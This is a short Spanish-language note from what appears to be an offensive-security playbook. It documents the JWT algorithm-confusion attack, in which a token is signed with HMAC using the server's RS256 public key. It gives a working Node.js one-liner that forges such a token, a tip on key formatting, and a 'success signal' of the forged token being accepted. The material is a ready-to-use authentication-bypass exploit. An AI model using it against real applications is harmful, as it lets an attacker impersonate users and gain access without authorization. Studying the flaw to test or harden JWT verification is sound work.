---
type: primitive
class: jwt-attack
tags: [jwt, rs256, hs256, node, express, auth-bypass]
created: 2026-12-22
verified: false
---

# Primitiva: confusión RS256 → HS256

**Qué es:** se firma con HMAC usando la clave pública como secreto; el servidor
pasa esa misma clave a un verificador que acepta ambos algoritmos.
**Aplica a:** cualquier app RS256 con clave pública accesible y algoritmo sin fijar.

**Uso:**
```bash
node -e 'const c=require("crypto"),k=require("fs").readFileSync(process.argv[1]);
const b=x=>Buffer.from(x).toString("base64url");
const s=b(JSON.stringify({alg:"HS256",typ:"JWT"}))+"."+b(process.argv[2]);
console.log(s+"."+c.createHmac("sha256",k).update(s).digest("base64url"))' jwt.pub "$CLAIMS_JSON"
```
Prueba la clave con y sin salto de línea final: el HMAC depende de cada byte.

**Señal de éxito:** token forjado aceptado; con otra clave, 401.
**Referencias:** PortSwigger, JWT algorithm confusion; skill `jwt-analysis`.
